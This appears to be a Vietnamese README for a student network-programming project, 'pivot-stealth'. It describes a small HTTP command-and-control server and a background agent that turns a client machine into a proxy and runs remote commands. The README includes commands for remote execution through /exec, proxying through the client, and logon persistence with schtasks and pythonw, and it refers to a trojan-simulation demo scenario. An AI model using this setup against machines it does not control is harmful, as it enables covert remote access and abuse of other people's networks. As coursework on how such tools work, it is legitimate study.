# pivot-stealth

Đồ án Lập trình mạng — **C2 HTTP nhỏ + agent trên máy client**, cho phép dùng mạng của client làm proxy ra Internet và chạy lệnh từ xa trên client.

- Server: HTTP C2 `:18443` (agent gọi vào lấy lệnh/task), proxy `:18081` (nhận `http://` GET và `CONNECT` cho https/any TCP), discovery UDP `:18444`.
- Agent: chỉ **gọi ra** server ~1 lần/giây (sau NAT/4G vẫn chạy), tự nối lại khi mất mạng, chạy ngầm được, không listen cổng nào.
- Chỉ cần Python 3.8+ (`server.py`, `agent.py`); không thư viện ngoài. Windows dùng `py`.

## Tải về

```bash
git clone https://github.com/TranQuy-lab/pivot-stealth.git
cd pivot-stealth
```

Hoặc trên GitHub: nút **Code → Download ZIP** (hoặc tải `pivot-stealth-code.zip` trong repo).

## Chạy nhanh

### 1) Máy server (IP cố định / cùng LAN)

```bash
python3 server.py
```

Mặc định bind `0.0.0.0`: C2 **18443**, proxy **18081**, UDP **18444**; token `LAPTOP-TOKEN-999`.
Server in ra các IP LAN kèm lệnh dùng thử. Đổi token: `TOKENS=a,b python3 server.py`.

### 2) Máy client (máy cần "mượn mạng")

```bash
python3 agent.py        # Windows: py agent.py
```

Agent mặc định gọi `http://192.168.1.19:18443/` (IP máy server lúc demo). Khác thì:

```bash
SERVER_URL=http://<IP_SERVER>:18443/ TOKEN=LAPTOP-TOKEN-999 python3 agent.py
# PowerShell: $env:SERVER_URL="http://<IP_SERVER>:18443/"; $env:TOKEN="LAPTOP-TOKEN-999"; py agent.py
```

### 3) Dùng mạng client làm proxy

```bash
curl -x http://<IP_SERVER>:18081 https://ifconfig.me          # ra IP công cộng của client
curl -x http://<IP_SERVER>:18081 http://example.com/
ssh -o ProxyCommand='nc -X connect -x <IP_SERVER>:18081 %h %p' git@github.com
```

### 4) Chạy lệnh trên client (`/exec`)

```bash
curl -s -G "http://<IP_SERVER>:18443/exec" \
  --data-urlencode "token=LAPTOP-TOKEN-999" \
  --data-urlencode "cmd=whoami"          # Windows nhiều vế: "whoami & hostname & ipconfig"
```

## Tự chạy khi đăng nhập Windows

```bat
schtasks /create /tn "PivotAgent" /tr "pythonw C:\pivot\agent.py" /sc onlogon /f
```

## File trong repo

| File | Việc |
|---|---|
| `server.py` | Server: C2 HTTP (task/result cho agent), proxy 18081 (`GET http://`, `CONNECT`), discovery UDP |
| `agent.py` | Agent trên client: poll task, tải URL hộ, tunnel CONNECT, chạy lệnh `/exec` |
| `discover.py` | Agent tự dò server trong LAN (broadcast UDP 18444) — `SERVER_URL=auto` |
| `rendezvous.py` | Điểm hẹn qua HTTP cho mạng khác LAN / IP động |
| `egress_proxy.py` | Proxy HTTP đơn giản chạy phía server (test luồng proxy) |
| `run.sh`, `run-win.bat` | Script chạy nhanh server + client |
| `KICH_BAN_DEMO.md` | Kịch bản demo giả lập trojan 7 bước (autostart, mất mạng, exec, proxy) |
| `DE_CUONG.md`, `DE_CUONG.docx` | Đề cương chi tiết đồ án — bản Word để nộp và bản markdown |
| `HUONG_DAN.md` | Hướng dẫn đầy đủ: biến môi trường, Docker 2 mạng, giới hạn |
| `GHICHU.md` | Ghi chú chạy ngầm / test Colab / discover |
| `BAO_CAO.md` | Báo cáo môn học |
| `demo/` | `docker-compose.yml`, `run_demo.sh`, `relay.py` — demo 2 mạng tách nhau bằng Docker |

## Demo nhanh trên 1 máy (Docker)

```bash
# trong thư mục pivot-stealth
docker run -d --name pivot-client --restart unless-stopped \
  -e SERVER_URL=http://<IP_SERVER>:18443/ -v "$PWD:/app:ro" \
  python:3.12-slim python -u /app/agent.py
curl -x http://<IP_SERVER>:18081 https://ifconfig.me
```

Chi tiết + các bước diễn: xem [`KICH_BAN_DEMO.md`](KICH_BAN_DEMO.md) và [`HUONG_DAN.md`](HUONG_DAN.md).

## Giới hạn

- 1 agent / token; session dùng cho proxy là `PROXY_TOKEN` (mặc định token đứng đầu `TOKENS`).
- Proxy 18081 không xác thực (ai gọi tới cũng dùng được) — chặn IP nguồn bằng firewall nếu cần.
- Proxy: `GET http://` (body tối đa 2 MB) và `CONNECT` (TLS đầu-cuối); không parse POST/PUT.
- `/exec`: chạy bằng quyền tài khoản agent, timeout 20s; token sai → 404; chưa có agent → 503; quá 15s → 504.
- Token đi trên HTTP thường (không HTTPS) — đừng để lộ token.
